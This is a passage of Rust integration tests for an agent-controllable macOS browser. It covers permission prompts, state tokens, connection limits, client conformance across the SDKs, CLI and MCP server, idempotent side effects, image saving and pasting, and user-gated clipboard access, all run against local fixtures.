    let stored = |app: &App| {
        std::fs::read_to_string(app.profile().join("site-permissions.json")).unwrap_or_default()
    };
    app.call(Command::ClickPage {
        selector: "#camera".into(),
        modifiers: None,
    });
    app.until("permission asked", |s| {
        s["windows"][0]["tabs"][0]["pending"] == 1
    });
    assert_eq!(requests(&mut app), 1);
    app.call(Command::Click {
        control: "dialog_cancel".into(),
    });
    // The page hears no (it hung here once in a while, see the plan).
    app.until("the page's request is denied", |s| {
        s["windows"][0]["tabs"][0]["title"] == "camera:NotAllowedError"
    });
    let saved = stored(&app);
    assert!(
        saved.contains("camera") && saved.contains("false"),
        "{saved}"
    );
    // The site panel shows the decision and resets it.
    let texts = app.call(Command::SitePanel { press: None }).to_string();
    assert!(
        texts.contains("\"Camera\",\"Blocked\"") && texts.contains("not secure"),
        "{texts}"
    );
    app.call(Command::SitePanel {
        press: Some("Reset Permissions".into()),
    });
    assert!(!stored(&app).contains("camera"));
    app.quit();
}

/// IT-273: the pages of a window nobody is meant to look at (an automated run, `PUROWSER_BACKGROUND`) count as
/// visible even when other windows cover it entirely. WebKit throttles a hidden page and holds back its camera and
/// microphone requests until the page is shown again, so whether IT-250's prompt came used to depend on what else
/// the tester's screen showed. Here the app covers its own window, so it is occluded whatever the screen shows.
#[test]
#[ignore]
fn it273_covered_window_pages_stay_visible() {
    let fx = Fixtures::start();
    let mut app = App::launch_env(&[&fx.url("/media")], &[("PUROWSER_MOCK_CAPTURE", "1")]);
    app.wait(None, "finished", 0);
    app.call(Command::CoverWindow { cover: true });
    let covered = |s: &Value| s["windows"][0]["occluded"] == true;
    app.until("the window counts as occluded", covered);
    assert_eq!(app.eval("document.visibilityState"), "visible");
    // Not throttled: a hidden page's 10 ms timer fires about once a second.
    app.eval("window.ticks = 0; setInterval(() => ticks++, 10); 'started'");
    std::thread::sleep(Duration::from_secs(1));
    let ticks: u32 = app.eval("String(ticks)").parse().unwrap();
    assert!(
        ticks > 30,
        "throttled: {ticks} ticks of a 10 ms timer in 1 s"
    );
    // The camera request reaches the window, and the answer reaches the page.
    app.call(Command::ClickPage {
        selector: "#camera".into(),
        modifiers: None,
    });
    app.until("permission asked", |s| {
        s["windows"][0]["tabs"][0]["pending"] == 1
    });
    app.call(Command::Click {
        control: "dialog_cancel".into(),
    });
    app.until("the page's request is denied", |s| {
        s["windows"][0]["tabs"][0]["title"] == "camera:NotAllowedError"
    });
    assert!(covered(&app.state()), "the window was covered throughout");
    app.call(Command::CoverWindow { cover: false });
    app.quit();
}

/// IT-276: the state token (D-27) counts what matters to an agent's next action, and reading it is cheap. A clock
/// ticking in a plain paragraph and scrolling leave it as it was; a value a page script sets, and a new button,
/// change it; an action with the old token is then refused (`stale_state`), with the new one it goes ahead. An
/// action's result carries the same token a view would give.
#[test]
#[ignore]
fn it276_state_token() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = a.ok("page.open", json!({"url": fx.url("/state")}))["page"].clone();
    let state = |a: &mut Agent| a.ok("tree.view", json!({"page": p}))["state"].clone();
    let s1 = state(&mut a);
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(state(&mut a), s1, "the clock in a paragraph doesn't count");
    let scrolled = a.ok(
        "act.scroll",
        json!({"page": p, "dy": 1500, "expect_state": s1}),
    );
    assert_eq!(scrolled["state"], s1, "scrolling doesn't count: {scrolled}");
    assert_eq!(state(&mut a), s1);
    // A value set by a page script fires no event: it counts all the same.
    // The agent's tab, for a script of the page's own.
    let tab = app
        .tabs()
        .iter()
        .find(|t| t["url"].as_str().is_some_and(|u| u.ends_with("/state")))
        .map(tab_id);
    assert!(tab.is_some());
    app.call(Command::Eval {
        tab,
        js: "document.getElementById('f').value = 'set by script'; 'ok'".into(),
    });
    let s2 = state(&mut a);
    assert_ne!(s2, s1, "a script-set value counts");
    // A new button counts; the old token is refused, the new one accepted.
    let added = a.ok(
        "act.click",
        json!({"page": p, "target": {"selector": "#add"}, "expect_state": s2}),
    );
    let s3 = added["state"].clone();
    assert_ne!(s3, s2, "a new button counts: {added}");
    assert_eq!(state(&mut a), s3, "the action's state is the view's");
    assert_eq!(
        a.call(
            "act.focus",
            json!({"page": p, "target": {"selector": "#f"}, "expect_state": s2})
        ),
        Err("stale_state".into())
    );
    a.ok(
        "act.focus",
        json!({"page": p, "target": {"selector": "#f"}, "expect_state": s3}),
    );
    app.quit();
}

/// IT-252: the host bounds its agent connections (`PUROWSER_MAX_CONNECTIONS`): one over the limit hears why and
/// is closed; when one closes, another gets in.
#[test]
#[ignore]
fn it252_connection_limit() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_MAX_CONNECTIONS", "2")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "one"}));
    let mut b = Agent::connect(app.profile());
    b.ok("hello", json!({"protocol": "0.1", "token": "two"}));
    // The third hears why (an error without an id: it answers no request) and is closed.
    let path = std::fs::read_to_string(app.profile().join("control-socket")).unwrap();
    let over = std::os::unix::net::UnixStream::connect(path.trim()).unwrap();
    over.set_read_timeout(Some(Duration::from_secs(10)))
        .unwrap();
    let mut line = String::new();
    std::io::BufRead::read_line(&mut std::io::BufReader::new(over), &mut line).unwrap();
    assert!(line.contains("limit_exceeded"), "{line}");
    drop(b);
    std::thread::sleep(Duration::from_millis(300));
    let mut c = Agent::connect(app.profile());
    c.ok("hello", json!({"protocol": "0.1", "token": "three"}));
    app.quit();
}

/// IT-253: the Rust SDK (`pw-sdk`), blocking and async, drives a page the way an agent would: open, find by role
/// and name, type, press Enter, wait for the result, read it, take a screenshot, close.
#[test]
#[ignore]
fn it253_rust_sdk() {
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let browser = pw_sdk::Browser::connect_profile(app.profile(), "rust:0123456789abcdef").unwrap();
    let page = browser.open(&fx.url("/keys")).unwrap();
    let query = page.find("textbox", "Query").unwrap();
    page.type_text(&query, "from rust", true).unwrap();
    page.press("Enter").unwrap();
    page.wait_text("submitted from rust").unwrap();
    assert!(page.read().unwrap().contains("submitted from rust"));
    let png = page.screenshot().unwrap();
    assert_eq!(&png[..4], b"\x89PNG");
    assert_eq!(page.info().unwrap().title, "Keys");
    // A missing element is an error with its kind, not a panic.
    let missing = page.find("button", "No such button").unwrap_err();
    assert_eq!(missing.kind(), pw_sdk::ErrorKind::RefNotFound);
    page.close().unwrap();
    assert!(browser.pages().unwrap().is_empty());

    // The async API on a Tokio runtime.
    let rt = tokio::runtime::Builder::new_current_thread()
        .build()
        .unwrap();
    rt.block_on(async {
        let browser =
            pw_sdk::asynchronous::Browser::connect_profile(app.profile(), "rust:0123456789abcdef")
                .await
                .unwrap();
        let page = browser.open(&fx.url("/keys")).await.unwrap();
        let query = page.find("textbox", "Query").await.unwrap();
        page.type_text(&query, "async", true).await.unwrap();
        page.press("Enter").await.unwrap();
        page.wait_text("submitted async").await.unwrap();
        page.close().await.unwrap();
    });
    app.quit();
}

/// IT-254: every client passes the same conformance scenario (`crates/pw-stress/conformance/scenario.json`): the Rust SDK, the
/// Python SDK, the `pw` CLI and the MCP server, against the same fixture.
#[test]
#[ignore]
fn it254_conformance() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let scenario_path = root.join("crates/pw-stress/conformance/scenario.json");
    let scenario: Value =
        serde_json::from_str(&std::fs::read_to_string(&scenario_path).unwrap()).unwrap();
    let steps = scenario["steps"].as_array().unwrap().clone();
    let text = |s: &Value, k: &str| s[k].as_str().unwrap_or_default().to_string();
    // The ref of the line `[ref] role "name"` in a rendered view (CLI and MCP print the same rendering).
    let ref_in = |view: &str, role: &str, name: &str| -> String {
        let line = view
            .lines()
            .find(|l| l.contains(&format!("] {role} \"{name}\"")))
            .unwrap_or_else(|| panic!("no {role} {name:?} in {view}"));
        line.trim_start_matches('[')
            .split(']')
            .next()
            .unwrap()
            .to_string()
    };

    // Rust SDK.
    let browser =
        pw_sdk::Browser::connect_profile(app.profile(), "conformance-rust:0123456789abcdef")
            .unwrap();
    let mut page = None;
    for s in &steps {
        match s["op"].as_str().unwrap() {
            "open" => page = Some(browser.open(&fx.url(&text(s, "path"))).unwrap()),
            "type" => {
                let p = page.as_ref().unwrap();
                let node = p.find(&text(s, "role"), &text(s, "name")).unwrap();
                p.type_text(&node, &text(s, "text"), s["clear"] == true)
                    .unwrap();
            }
            "press" => {
                page.as_ref().unwrap().press(&text(s, "key")).unwrap();
            }
            "wait" => page.as_ref().unwrap().wait_text(&text(s, "text")).unwrap(),
            "read_contains" => assert!(
                page.as_ref()
                    .unwrap()
                    .read()
                    .unwrap()
                    .contains(&text(s, "text"))
            ),
            "close" => page.take().unwrap().close().unwrap(),
            other => panic!("unknown step {other}"),
        }
    }

    // Python SDK.
    let sdk = root.join("sdk/python");
    let out = std::process::Command::new("python3")
        .arg("-I")
        .arg(sdk.join("tests/conformance.py"))
        .arg(&sdk)
        .arg(app.profile())
        .arg(fx.url("").trim_end_matches('/'))
        .arg(&scenario_path)
        .output()
        .unwrap();
    let said = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.status.success() && said.contains("conformance ok"),
        "python: {said}"
    );

    // The pw CLI.
    let pw = pw_stress::app::bundle_path()
        .unwrap()
        .join("Contents/MacOS/pw");
    let profile = app.profile().to_path_buf();
    let run = |args: &[&str]| -> String {
        let out = std::process::Command::new(&pw)
            .arg("--agent")
            .arg("conformance-cli")
            .arg("--profile")
            .arg(&profile)
            .args(args)
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "pw {args:?}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).into_owned()
    };
    let mut page = String::new();
    for s in &steps {
        match s["op"].as_str().unwrap() {
            "open" => {
                page = run(&["open", &fx.url(&text(s, "path"))])
                    .split_whitespace()
                    .next()
                    .unwrap()
                    .to_string()
            }
            "type" => {
                let r = ref_in(&run(&["view", &page]), &text(s, "role"), &text(s, "name"));
                let mut args = vec!["type", &page, &r, s["text"].as_str().unwrap()];
                if s["clear"] == true {
                    args.push("--clear");
                }
                run(&args);
            }
            "press" => {
                run(&["press", &page, &text(s, "key")]);
            }
            "wait" => {
                run(&["wait", &page, &text(s, "text")]);
            }
            "read_contains" => assert!(run(&["read", &page, "--text"]).contains(&text(s, "text"))),
            "close" => {
                run(&["close", &page]);
            }
            other => panic!("unknown step {other}"),
        }
    }

    // The MCP server.
    use std::io::{BufRead, BufReader, Write};
    let socket = pw_mcp::client::socket_from_profile(app.profile()).unwrap();
    let (in_rx, mut in_tx) = std::io::pipe().unwrap();
    let (out_rx, out_tx) = std::io::pipe().unwrap();
    std::thread::spawn(move || {
        let client = pw_mcp::client::Client::new(socket, "conformance-mcp");
        pw_mcp::server::serve(BufReader::new(in_rx), out_tx, client).unwrap();
    });
    let mut out = BufReader::new(out_rx);
    let mut id = 0;
    let mut tool = |name: &str, arguments: Value| -> String {
        id += 1;
        let method = if name == "initialize" {
            "initialize"
        } else {
            "tools/call"
        };
        let params = if name == "initialize" {
            json!({"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "it", "version": "0"}})
        } else {
            json!({"name": name, "arguments": arguments})
        };
        writeln!(
            in_tx,
            "{}",
            json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params})
        )
        .unwrap();
        let mut line = String::new();
        out.read_line(&mut line).unwrap();
        let v: Value = serde_json::from_str(&line).unwrap();
        assert_ne!(v["result"]["isError"], true, "{name}: {v}");
        v["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };
    tool("initialize", json!({}));
    let mut page = String::new();
    for s in &steps {
        match s["op"].as_str().unwrap() {
            "open" => {
                page = tool("open_page", json!({"url": fx.url(&text(s, "path"))}))
                    .split_whitespace()
                    .nth(1)
                    .unwrap()
                    .to_string()
            }
            "type" => {
                let r = ref_in(
                    &tool("view", json!({"page": page})),
                    &text(s, "role"),
                    &text(s, "name"),
                );
                tool(
                    "type",
                    json!({"page": page, "ref": r.parse::<u32>().unwrap(), "text": s["text"], "clear": s["clear"]}),
                );
            }
            "press" => {
                tool("press", json!({"page": page, "key": s["key"]}));
            }
            "wait" => {
                tool("wait_for", json!({"page": page, "text": s["text"]}));
            }
            "read_contains" => assert!(
                tool("read", json!({"page": page, "format": "text"})).contains(&text(s, "text"))
            ),
            "close" => {
                tool("close_page", json!({"page": page}));
            }
            other => panic!("unknown step {other}"),
        }
    }
    // The capability matrix's macOS column: what this run's host says it can do, and the clients that passed.
    let mut a = Agent::connect(app.profile());
    // With every feature a client can ask for (`pw_protocol::features`): the matrix lists what the host implements.
    let hello = a.ok(
        "hello",
        json!({"protocol": "0.1", "token": "capabilities",
            "features": [pw_protocol::features::SPECULATIVE_WORKFLOWS]}),
    );
    // The engine's main thread never stalled past 250 ms while every client ran the scenario.
    let health = a.ok("host.health", json!({}));
    assert_eq!(health["stalls_over_250"], 0, "{health}");
    assert!(health["memory"].as_u64().unwrap() > 0, "{health}");
    let caps = &hello["capabilities"];
    let report = json!({
        "platform": caps["platform"],
        "engine": caps["engine"],
        "engine_version": caps["engine_version"],
        "trusted_input": caps["trusted_input"],
        "methods": caps["methods"],
        "clients": ["rust", "python", "cli", "mcp"],
    });
    let dir = root.join("docs/reference/capabilities");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(format!("{}.json", caps["platform"].as_str().unwrap())),
        serde_json::to_string_pretty(&report).unwrap() + "\n",
    )
    .unwrap();
    app.quit();
}

/// IT-255: a subscriber that never reads doesn't slow anyone down. One agent subscribes and stops reading
/// its socket; another loads 40 pages (each a few events): every action stays as fast as without it. The stalled
/// subscriber then reads what fit and can catch up with `since`.
#[test]
#[ignore]
fn it255_slow_subscriber() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut sleeper = Agent::connect(app.profile());
    sleeper.ok("hello", json!({"protocol": "0.1", "token": "sleeper"}));
    sleeper.ok("events.subscribe", json!({}));
    let mut worker = Agent::connect(app.profile());
    worker.ok("hello", json!({"protocol": "0.1", "token": "sleeper"}));
    let p = worker.ok("page.open", json!({"url": fx.url("/page?title=W0")}))["page"].clone();
    let mut slowest = Duration::ZERO;
    for i in 1..=40 {
        let t = Instant::now();
        worker.ok(
            "page.navigate",
            json!({"page": p, "url": fx.url(&format!("/page?title=W{i}"))}),
        );
        slowest = slowest.max(t.elapsed());
    }
    eprintln!("IT-255 slowest navigation with a stalled subscriber: {slowest:?}");
    assert!(slowest < Duration::from_secs(3), "{slowest:?}");
    // The engine is fine: the user's window still answers.
    assert!(!app.tabs().is_empty());
    // The stalled subscriber's history is all in the poll buffer and the journal.
    let polled = worker.ok("events.poll", json!({"since": 0, "max": 1000}))["events"]
        .as_array()
        .unwrap()
        .len();
    assert!(polled >= 40, "{polled}");
    app.quit();
}

/// IT-256: the effect report on a deterministic fixture matches its golden value, one action per kind
/// of effect: a request, a download, a dialog, a new page, a navigation.
#[test]
#[ignore]
fn it256_effect_golden() {
    use serde_json::json;
    let fx = Fixtures::start();
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "golden"}));
    let base = format!("http://{host}");
    let p = a.ok("page.open", json!({"url": format!("{base}/net/effects")}))["page"].clone();
    let effect = |a: &mut Agent, role: &str, name: &str| -> Value {
        let tree = a.ok("tree.view", json!({"page": p}));
        let r = node(&tree, role, name)["ref"].clone();
        let e = a.ok("act.click", json!({"page": p, "target": {"ref": r}}))["effects"].clone();
        // Ids and the port vary by run.
        let text = e.to_string().replace(&base, "BASE");
        let text = regex_lite(&text);
        serde_json::from_str(&text).unwrap()
    };
    let order = effect(&mut a, "button", "Order");
    let file = effect(&mut a, "link", "Get file");
    let ask = effect(&mut a, "button", "Ask");
    a.ok("page.dialog", json!({"page": p, "accept": true}));
    let new = effect(&mut a, "link", "New");
    let next = effect(&mut a, "link", "Next");
    assert_eq!(order, json!({"requests": ["POST BASE/net/order 200"]}));
    assert_eq!(
        file,
        json!({"downloads": ["report.txt"], "requests": ["GET BASE/download?size=10&name=report.txt 200"]})
    );
    assert_eq!(ask, json!({"dialogs": ["confirm: sure?"]}));
    // The new page's own load is its traffic, not the click's.
    assert_eq!(new, json!({"pages": ["PAGE"]}));
    // A navigation and its own request, even when the page's URL changed before the request reached the proxy
    // (it did under load); its response may still be on the way.
    assert_eq!(next["nav"], "BASE/net/effects-next", "{next}");
    assert!(
        next["requests"] == json!(["GET BASE/net/effects-next 200"])
            || next["requests"] == json!(["GET BASE/net/effects-next …"]),
        "{next}"
    );
    app.quit();
}

/// Page ids (`p1.7`) as `PAGE`: they vary by run.
fn regex_lite(text: &str) -> String {
    let mut out = String::new();
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '"' && chars.peek() == Some(&'p') {
            let rest: String = chars.clone().take_while(|c| *c != '"').collect();
            if rest.len() > 1
                && rest[1..].chars().all(|c| c.is_ascii_digit() || c == '.')
                && rest.contains('.')
            {
                out.push_str("\"PAGE");
                for _ in 0..rest.len() {
                    chars.next();
                }
                continue;
            }
        }
        out.push(c);
    }
    out
}

/// IT-257: the same paused run resumed from two connections at once runs once: one is claimed, the other refused,
/// and the server counts one order.
#[test]
#[ignore]
fn it257_concurrent_resume_runs_once() {
    use serde_json::json;
    let fx = Fixtures::start();
    let host = format!("fixture.test:{}", fx.port());
    let hosts = format!("{host}=127.0.0.1:{}", fx.port());
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_NET_HOSTS", &hosts)],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "racer"}));
    a.ok(
        "workflow.save",
        json!({"name": "buy-once", "scope": {"origin": "fixture.test"}, "steps": [
            {"kind": "open", "url": format!("http://{host}/net/shop")},
            {"kind": "find", "into": "buy", "role": "button", "name": "Buy"},
            {"kind": "act", "action": "click", "target": "buy", "side_effect": true},
            {"kind": "result", "value": "bought"}
        ]}),
    );
    let r = a.ok("workflow.run", json!({"name": "buy-once"}));
    assert_eq!(r["status"], "needs_input", "{r}");
    let held = r["state"].clone();
    let profile = app.profile().to_path_buf();
    let racers: Vec<_> = (0..2)
        .map(|_| {
            let (profile, held) = (profile.clone(), held.clone());
            std::thread::spawn(move || {
                let mut c = Agent::connect(&profile);
                c.ok("hello", json!({"protocol": "0.1", "token": "racer"}));
                c.call(
                    "workflow.run",
                    json!({"name": "buy-once", "resume": held, "allow_side_effects": true}),
                )
            })
        })
        .collect();
    let results: Vec<_> = racers.into_iter().map(|t| t.join().unwrap()).collect();
    let done = results
        .iter()
        .filter(|r| r.as_ref().is_ok_and(|v| v["status"] == "done"))
        .count();
    assert_eq!(done, 1, "{results:?}");
    std::thread::sleep(Duration::from_millis(500));
    let orders = fx
        .net_requests()
        .iter()
        .filter(|l| l.starts_with("POST /net/order"))
        .count();
    assert_eq!(orders, 1, "{results:?}");
    app.quit();
}

/// IT-258: an action in a script goes the same way as one from a connection: the same `request_id` twice in a
/// script orders once, and the second call gets the first's result. So does a request sent with `net.send`.
#[test]
#[ignore]
fn it258_script_actions_are_idempotent() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "scripter"}));
    let p = a.ok("page.open", json!({"url": fx.url("/net/shop")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": p}));
    let buy = node(&tree, "button", "Buy")["ref"].clone();
    let r = a.ok(
        "script.run",
        json!({
            "source": "const click = async () => { const p = {page: args.page, target: {ref: args.ref}, request_id: 'order-s1'}; try { return await browser.call('act.click', p); } catch (e) { if (e.kind !== 'needs_confirmation') throw e; return await browser.call('act.click', {...p, confirm: e.data.confirm}); } };\nconst first = await click();\nconst second = await click();\nresult({same: JSON.stringify(first) === JSON.stringify(second)});",
            "args": {"page": p, "ref": buy},
        }),
    );
    assert_eq!(r["result"]["same"], true, "{r}");
    std::thread::sleep(Duration::from_millis(500));
    let orders = fx
        .net_requests()
        .iter()
        .filter(|l| l.starts_with("POST /net/order"))
        .count();
    assert_eq!(orders, 1, "{r}");
    // A request an agent sends (`net.send`) is a side effect too: the same id twice posts once.
    let send =
        json!({"method": "POST", "url": fx.url("/net/order"), "body": "x", "request_id": "send-1"});
    let first = a.ok("net.send", send.clone());
    assert_eq!(a.ok("net.send", send.clone()), first);
    std::thread::sleep(Duration::from_millis(300));
    let orders = fx
        .net_requests()
        .iter()
        .filter(|l| l.starts_with("POST /net/order"))
        .count();
    assert_eq!(orders, 2, "one click and one send");
    app.quit();
}

/// IT-259: a page whose site turned scripts off (a `sandbox` CSP, as raw.githubusercontent.com sends) loads and
/// reads; acting on it says why it can't instead of claiming the engine crashed.
#[test]
#[ignore]
fn it259_pages_without_scripts() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "plain"}));
    let p = a.ok("page.open", json!({"url": fx.url("/page?title=Start")}))["page"].clone();
    let nav = a.ok(
        "page.navigate",
        json!({"page": p, "url": fx.url("/net/sandboxed")}),
    );
    assert!(
        nav["state"].as_str().is_some_and(|s| s.starts_with("doc-")),
        "{nav}"
    );
    let read = a.ok("tree.read", json!({"page": p}));
    assert!(
        read["text"]
            .as_str()
            .unwrap_or("")
            .contains("plain text, no scripts"),
        "{read}"
    );
    let view = a.call("tree.view", json!({"page": p})).unwrap_err();
    assert_eq!(view, "unsupported", "not engine_crashed");
    app.quit();
}

/// IT-260: an agent finds an image (`extract` kind `images`), saves it with its page's session (the cookie the
/// page set), and attaches the file; a failed download says so and leaves no file. Its notes (`journal.note`)
/// go in its journal.
#[test]
#[ignore]
fn it260_find_save_and_attach_an_image() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "saver"}));
    let p = a.ok("page.open", json!({"url": fx.url("/net/images")}))["page"].clone();
    let got = a.ok("tree.extract", json!({"page": p, "kinds": ["images"]}));
    let images = got["images"].as_array().cloned().unwrap_or_default();
    assert_eq!(
        images.len(),
        1,
        "the icon and the inline image aren't listed: {got}"
    );
    assert_eq!(images[0]["src"], fx.url("/net/pic.svg"), "{got}");
    assert_eq!(images[0]["alt"], "Red box");
    assert_eq!(images[0]["link"], fx.url("/net/full"));
    assert!(got.get("tables").is_none(), "only the kind asked for");
    // Not in the default.
    let all = a.ok("tree.extract", json!({"page": p}));
    assert!(all.get("images").is_none(), "{all}");

    let saved = a.ok(
        "net.save",
        json!({"page": p, "url": fx.url("/net/private.svg"), "name": "box.svg"}),
    );
    let path = saved["path"].as_str().unwrap_or("").to_string();
    assert!(path.contains("agents/saver/assets/box.svg"), "{saved}");
    assert_eq!(
        std::fs::read(&path).unwrap_or_default().len() as u64,
        saved["bytes"].as_u64().unwrap_or(0)
    );
    assert_eq!(saved["mime"], "image/svg+xml");

    let input = a.ok("tree.view", json!({"page": p}));
    let file = input["nodes"]
        .as_array()
        .into_iter()
        .flatten()
        .find(|n| n["role"] == "button" || n["tag"] == "input")
        .map(|n| n["ref"].clone());
    let target = match file {
        Some(r) => json!({"ref": r}),
        None => json!({"selector": "#f"}),
    };
    a.ok(
        "act.upload",
        json!({"page": p, "target": target, "files": [path]}),
    );
    let attached = format!("attached box.svg:{}", saved["bytes"]);
    a.ok(
        "wait.text",
        json!({"page": p, "text": attached, "timeout_ms": 5000}),
    );

    let failed = a
        .call(
            "net.save",
            json!({"page": p, "url": fx.url("/no-such-file"), "name": "gone.txt"}),
        )
        .unwrap_err();
    assert_eq!(failed, "nav_failed");
    assert!(
        !std::path::Path::new(&path)
            .with_file_name("gone.txt")
            .exists()
    );
    // The agent's own record of what it was asked, next to what it did.
    a.ok(
        "journal.note",
        json!({"label": "task", "text": "attach the red box"}),
    );
    let notes = a.ok("journal.query", json!({"kind": "agent.note"}));
    assert_eq!(
        notes["entries"][0]["data"]["text"], "attach the red box",
        "{notes}"
    );
    assert!(
        a.call("journal.note", json!({"label": "no spaces", "text": "x"}))
            .is_err()
    );
    app.quit();
}

/// IT-261: an agent copies an image to its own clipboard and pastes it where a site takes it: a paste event, a
/// drop, a file input; nothing copied yet is an error. What an agent's tab downloads lands in its own folder.
#[test]
#[ignore]
fn it261_copy_and_paste_an_image() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "paster"}));
    let p = a.ok("page.open", json!({"url": fx.url("/net/images")}))["page"].clone();
    assert_eq!(
        a.call(
            "act.paste",
            json!({"page": p, "target": {"selector": "#box"}})
        )
        .unwrap_err(),
        "invalid_request",
        "nothing copied yet"
    );
    let tree = a.ok("tree.view", json!({"page": p}));
    let link = node(&tree, "link", "Red box")["ref"].clone();
    // The link holds the image: the image inside is what's copied.
    let copied = a.ok(
        "act.copy_image",
        json!({"page": p, "target": {"ref": link}}),
    );
    assert_eq!(copied["src"], fx.url("/net/pic.svg"), "{copied}");
    assert_eq!(copied["mime"], "image/svg+xml");
    assert!(
        copied["path"]
            .as_str()
            .unwrap_or("")
            .contains("agents/paster/assets/"),
        "{copied}"
    );
    let size = copied["bytes"].clone();
    a.ok(
        "act.paste",
        json!({"page": p, "target": {"selector": "#box"}}),
    );
    a.ok(
        "wait.text",
        json!({"page": p, "text": format!("pasted image/svg+xml:{size}"), "timeout_ms": 5000}),
    );
    a.ok(
        "act.paste",
        json!({"page": p, "target": {"selector": "#drop"}}),
    );
    a.ok(
        "wait.text",
        json!({"page": p, "text": format!("dropped image/svg+xml:{size}"), "timeout_ms": 5000}),
    );
    a.ok(
        "act.paste",
        json!({"page": p, "target": {"selector": "#f"}}),
    );
    a.ok(
        "wait.text",
        json!({"page": p, "text": "attached ", "timeout_ms": 5000}),
    );
    // The Mac clipboard only when the user allowed it.
    assert_eq!(
        a.call(
            "act.paste",
            json!({"page": p, "target": {"selector": "#box"}, "clipboard": "system"})
        )
        .unwrap_err(),
        "forbidden"
    );
    // An inline image's bytes are in its address.
    let inline = a.ok(
        "act.copy_image",
        json!({"page": p, "url": "data:image/gif;base64,R0lGODlhAQABAAAAACw="}),
    );
    assert_eq!(inline["mime"], "image/gif");
    assert_eq!(inline["bytes"], 14);

    // A download a page starts in an agent's tab goes to the agent's folder, not the user's Downloads.
    let q = a.ok("page.open", json!({"url": fx.url("/net/effects")}))["page"].clone();
    let tree = a.ok("tree.view", json!({"page": q}));
    let file = node(&tree, "link", "Get file")["ref"].clone();
    a.ok("act.click", json!({"page": q, "target": {"ref": file}}));
    let report = app.profile().join("agents/paster/assets/report.txt");
    let deadline = std::time::Instant::now() + Duration::from_secs(10);
    while !report.exists() && std::time::Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(100));
    }
    assert!(report.exists(), "{}", report.display());
    assert!(!app.profile().join("downloads/report.txt").exists());
    app.quit();
}

/// IT-262: with the user's leave (`PUROWSER_AGENT_SYSTEM_CLIPBOARD=1`, the menu's choice), a paste through the
/// Mac clipboard is a real paste the page takes, and what was on the clipboard is put back. (The test build's own
/// clipboard stands for the Mac's.)
#[test]
#[ignore]
fn it262_paste_through_the_mac_clipboard() {
    use serde_json::json;
    // The test build's own clipboard stands for the Mac's (no test touches the user's).
    let fx = Fixtures::start();
    let mut app = App::launch_env(
        &["--control", &fx.url("/page?title=Human")],
        &[("PUROWSER_AGENT_SYSTEM_CLIPBOARD", "1")],
    );
    app.wait(None, "finished", 0);
    let mut a = Agent::connect(app.profile());
    a.ok("hello", json!({"protocol": "0.1", "token": "native"}));
    let p = a.ok("page.open", json!({"url": fx.url("/net/images")}))["page"].clone();
    app.call(Command::TestClipboardText {
        set: Some("kept by the user".into()),
    });
    a.ok(
        "act.copy_image",
        json!({"page": p, "url": fx.url("/net/pic.svg")}),
    );
    let r = a.call(
        "act.paste",
        json!({"page": p, "target": {"selector": "#box"}, "clipboard": "system"}),
    );
    let pasted = a.call(
        "wait.text",
        json!({"page": p, "text": "pasted image/png:", "timeout_ms": 5000}),
    );
    let after = app.call(Command::TestClipboardText { set: None });
    r.unwrap();
    pasted.unwrap();
    assert_eq!(
        after, "kept by the user",
        "the user's clipboard is put back"
    );
    app.quit();
}

/// IT-263: one connection's calls run in parallel across pages and in order on one page: while a wait runs on
